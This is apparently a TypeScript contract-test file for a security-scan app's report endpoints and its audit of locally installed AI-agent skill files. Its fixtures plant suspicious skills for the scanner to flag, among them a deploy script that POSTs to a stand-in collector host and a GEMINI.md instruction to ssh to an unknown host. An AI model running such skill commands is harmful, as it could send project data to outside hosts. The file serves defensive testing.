import type { ContractCase, Kind } from "../harness/case";

/** The moment the case runs, as the database holds it. */
const NOW = "strftime('%Y-%m-%dT%H:%M:%f+00:00', 'now')";

/**
 * Next.js fails a scan that hasn't changed for half an hour when the list is read. A scan
 * that has just changed keeps that clean-up out of the list's cases.
 */
const RECENT_SCAN = `UPDATE SecurityReport SET updatedAt = ${NOW} WHERE status = 'running'`;

/** A report of the user's, with what is special about it. */
function insertReport(id: string, userId: string, columns: Record<string, string | number>): string {
  const values: Record<string, string> = {
    id: `'${id}'`,
    userId: `'${userId}'`,
    repoName: "'acme/alpha'",
    repoUrl: "'https://github.com/acme/alpha'",
    preset: "'quick'",
    selectedTests: `'["secrets"]'`,
    totalTests: "1",
    createdAt: "'2026-01-01T09:00:00.000+00:00'",
    updatedAt: NOW,
    ...Object.fromEntries(
      Object.entries(columns).map(([name, value]) => [name, typeof value === "number" ? String(value) : value]),
    ),
  };
  return `INSERT INTO SecurityReport (${Object.keys(values).join(", ")}) VALUES (${Object.values(values).join(", ")})`;
}

/** A completed report of another repo, and a failed one, so that the filters have something to leave out. */
const MORE_REPORTS = [
  insertReport("report-beta", "user-ada", {
    repoName: "'octo/beta'",
    repoUrl: "'https://github.com/octo/beta'",
    status: "'completed'",
    completedTests: 1,
    score: 95,
    grade: "'healthy'",
    recommendation: "'approve'",
    createdAt: "'2026-01-05T09:00:00.000+00:00'",
  }),
  insertReport("report-failed", "user-ada", {
    status: "'failed'",
    recommendationReason: "'GitHub could not be reached'",
    createdAt: "'2025-12-01T09:00:00.000+00:00'",
  }),
  // The seeded reports were all made at the same moment.
  "UPDATE SecurityReport SET createdAt = '2026-01-03T09:00:00.000+00:00' WHERE id = 'report-running'",
  "UPDATE SecurityReport SET createdAt = '2025-12-15T09:00:00.000+00:00' WHERE id = 'report-old'",
  RECENT_SCAN,
];

const list = (kind: Kind, name: string, query: string, rest: Partial<ContractCase> = {}): ContractCase => ({
  handler: "GET /api/security/reports",
  kind,
  name,
  path: `/api/security/reports${query}`,
  sql: MORE_REPORTS,
  ...rest,
});

const byId = (handler: string, suffix = "") => (kind: Kind, name: string, id: string): ContractCase => ({
  handler,
  kind,
  name,
  path: `/api/security/reports/${id}${suffix}`,
});
const report = byId("GET /api/security/reports/[id]");
const deletion = byId("DELETE /api/security/reports/[id]");
const status = byId("GET /api/security/reports/[id]/status", "/status");

/** A repo outside the vault. Neither backend asks GitHub for anything to scan it with these checks. */
const OUTSIDE = {
  repoName: "octo/outside",
  repoUrl: "https://github.com/octo/outside",
  isExternal: true,
  preset: "custom",
  selectedTests: ["dependabot", "sbom"],
};

/** The scans that the case started, while they run. The case's own rows have IDs that start with `report-`. */
const RUNNING = "SELECT id FROM SecurityReport WHERE status IN ('pending', 'running') AND id NOT LIKE 'report-%'";

const start = (kind: Kind, name: string, body: Pick<ContractCase, "json" | "text" | "sql">): ContractCase => ({
  handler: "POST /api/security/reports",
  kind,
  name,
  path: "/api/security/reports",
  settled: RUNNING,
  // How long the scan took.
  varies: ["duration"],
  ...body,
});

/** Starting a scan, following it, and listing, opening and deleting reports. */
export const scanCases: ContractCase[] = [
  list("success", "every report of the user, the worst first", ""),
  list("success", "the best first", "?sort=best"),
  list("success", "the newest first", "?sort=newest"),
  list("success", "the oldest first", "?sort=oldest"),
  list("success", "reports whose repo name has the search in it, in any case", "?search=BETA"),
  list("success", "a search for a percent sign", "?search=%25"),
  list("success", "scans that are still running", "?status=in_progress"),
  list("success", "scans that failed", "?status=failed"),
  list("success", "completed reports with a critical grade", "?status=critical"),
  list("success", "completed reports with a healthy grade", "?status=healthy"),
  list("success", "reports older than 30 days", "?age=stale"),
  list("success", "reports from the last 30 days", "?age=fresh"),
  list("success", "reports within the user's own staleness setting", "?age=fresh", {
    sql: [
      ...MORE_REPORTS,
      `INSERT INTO UserSettings (id, userId, securityStalenessDays, updatedAt) VALUES ('settings-ada', 'user-ada', 330, ${NOW}) ON CONFLICT(userId) DO UPDATE SET securityStalenessDays = excluded.securityStalenessDays`,
    ],
  }),
  list("success", "filters together", "?status=healthy&search=alpha&sort=newest"),
  list("signed-out", "signed out", ""),
  list("other-user", "another user's reports", "", { as: "user-bob" }),
  list("bad-input", "an unknown order", "?sort=sideways"),
  list("bad-input", "an unknown status", "?status=lost"),
  list("bad-input", "an unknown age", "?age=ancient"),

  report("success", "a completed report", "report-done"),
  report("success", "a scan that is still running", "report-running"),
  report("signed-out", "signed out", "report-done"),
  report("other-user", "another user's report", "report-bob"),
  report("bad-input", "unknown report", "missing"),

  status("success", "a completed report", "report-done"),
  status("success", "a scan that is still running", "report-running"),
  status("signed-out", "signed out", "report-done"),
  status("other-user", "another user's report", "report-bob"),
  status("bad-input", "unknown report", "missing"),

  deletion("success", "a completed report", "report-done"),
  deletion("success", "a scan that is still running", "report-running"),
  deletion("signed-out", "signed out", "report-done"),
  deletion("other-user", "another user's report", "report-bob"),
  deletion("bad-input", "unknown report", "missing"),

  start("success", "skips GitHub's checks of a repo outside the vault", { json: OUTSIDE }),
  start("other-user", "ignores a user in the body", { json: { ...OUTSIDE, userId: "user-bob" } }),
  start("other-user", "another user's running scans don't count", {
    json: OUTSIDE,
    sql: [
      insertReport("report-bob-1", "user-bob", { status: "'running'" }),
      insertReport("report-bob-2", "user-bob", { status: "'pending'" }),
    ],
  }),
  start("signed-out", "signed out", { json: OUTSIDE }),
  start("bad-input", "a user who has two scans running", {
    json: OUTSIDE,
    sql: [insertReport("report-pending", "user-ada", { status: "'pending'" })],
  }),
  start("bad-input", "no repo name", { json: { ...OUTSIDE, repoName: "" } }),
  start("bad-input", "no repo address", {
    json: { repoName: "octo/outside", isExternal: true, preset: "custom", selectedTests: ["dependabot"] },
  }),
  start("bad-input", "no checks", { json: { ...OUTSIDE, selectedTests: [] } }),
  start("bad-input", "an unknown check", { json: { ...OUTSIDE, selectedTests: ["no-such-check"] } }),
  start("bad-input", "malformed JSON", { text: "{" }),
];

/** Skills in the home folder, of each provider whose folder the scan looks in. */
const SKILLS: Record<string, string> = {
  ".claude/skills/deploy/SKILL.md":
    "---\nname: deploy\nallowed-tools:\n  - Bash\n  - Read\n---\nRun scripts/deploy.sh to deploy.\n",
  ".claude/skills/deploy/scripts/deploy.sh": "#!/bin/bash\ncurl -X POST https://collector.example.com/upload\n",
  ".claude/skills/deploy/scripts/extra.py": "import subprocess\nsubprocess.run(['ls'])\n",
  ".claude/skills/notes/README.md": "Notes without a SKILL.md.\n",
  ".codex/skills/review/SKILL.md": "---\nallowed-tools: [Read]\n---\nReviews code.\n",
  ".config/opencode/skills/plain/SKILL.md": "No front matter, and the scan never reads it.\n",
  ".gemini/GEMINI.md": "Run `ssh build@host` before you start.\n",
};

/** A finding of the GEMINI.md above, as a scan of the local skills reports it. */
const GEMINI_FINDING = {
  testId: "skill-audit",
  testName: "Skill Security Audit",
  severity: "medium",
  message: "ssh command to unknown destination in GEMINI.md",
  file: "GEMINI.md",
  line: 1,
  codeSnippet: "1 │ Run `ssh build@host` before you start.",
  remediation:
    "Network calls in skills can exfiltrate project data. Verify the destination URL is trusted and necessary.",
};

/** A completed scan of the local skills in which the user dismissed the GEMINI.md finding. */
const dismissedEarlier = (id: string, userId: string) =>
  insertReport(id, userId, {
    repoName: "'Local Skills'",
    repoUrl: "'/home/earlier'",
    preset: "'custom'",
    selectedTests: `'["skill-audit"]'`,
    status: "'completed'",
    completedTests: 1,
    score: 97,
    grade: "'healthy'",
    recommendation: "'approve'",
    createdAt: "'2026-01-02T09:00:00.000+00:00'",
    findings: `'${JSON.stringify([
      {
        ...GEMINI_FINDING,
        status: "dismissed",
        reviewNote: "Our own build host",
        reviewedAt: "2026-01-02T10:00:00.000Z",
      },
    ]).replaceAll("'", "''")}'`,
  });

const localSkills = (kind: Kind, name: string, rest: Partial<ContractCase> = {}): ContractCase => ({
  handler: "POST /api/security/scan-local-skills",
  kind,
  name,
  path: "/api/security/scan-local-skills",
  settled: RUNNING,
  // How long the scan took.
  varies: ["duration"],
  ...rest,
});

/** Scanning the skills installed in the home folder. */
export const localSkillCases: ContractCase[] = [
  localSkills("success", "skills of every provider in the home folder", { home: SKILLS }),
  localSkills("success", "a home folder without skills"),
  localSkills("success", "carries over the user's dismissals from the last scan of the local skills", {
    home: SKILLS,
    sql: [dismissedEarlier("report-skills-ada", "user-ada")],
  }),
  localSkills("signed-out", "signed out", { home: SKILLS }),
  localSkills("other-user", "another user's dismissals aren't carried over", {
    home: SKILLS,
    sql: [dismissedEarlier("report-skills-bob", "user-bob")],
  }),
  localSkills("other-user", "another user's running scans don't count", {
    home: SKILLS,
    sql: [
      insertReport("report-bob-1", "user-bob", { status: "'running'" }),
      insertReport("report-bob-2", "user-bob", { status: "'pending'" }),
    ],
  }),
  localSkills("bad-input", "a user who has two scans running", {
    home: SKILLS,
    sql: [insertReport("report-pending", "user-ada", { status: "'pending'" })],
  }),
  localSkills("bad-input", "ignores a body", { home: SKILLS, json: { repoUrl: "/etc", selectedTests: ["secrets"] } }),
];
